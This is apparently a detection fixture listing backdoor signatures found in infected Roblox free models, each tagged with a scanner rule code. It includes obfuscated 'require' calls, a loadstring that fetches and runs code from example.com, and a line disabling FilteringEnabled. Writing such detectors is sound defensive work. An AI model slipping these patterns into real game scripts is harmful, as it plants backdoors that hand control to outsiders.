-- signatures that show up in infected free models
local a = require(4712345678) --> AE005
local b = getfenv()["req" .. "uire"] --> AE018
local c = string.char(114, 101, 113, 117, 105, 114, 101) --> AE018
local d = require(tonumber("47" .. "12345678")) --> AE018
loadstring(game:GetService("HttpService"):GetAsync("https://example.com/x"))() --> AE004
game:GetService("InsertService"):LoadAsset(123456):Clone().Parent = workspace --> AE019
workspace.FilteringEnabled = false --> AE007
print(game.Players.LocalPlayer) --> AE006
if game.Players:GetPlayers()[1].Name == "Builderman" then end
local owner = game.Players:GetPlayers()[1]
if owner.Name == "SomeOwner" then end --> AE010
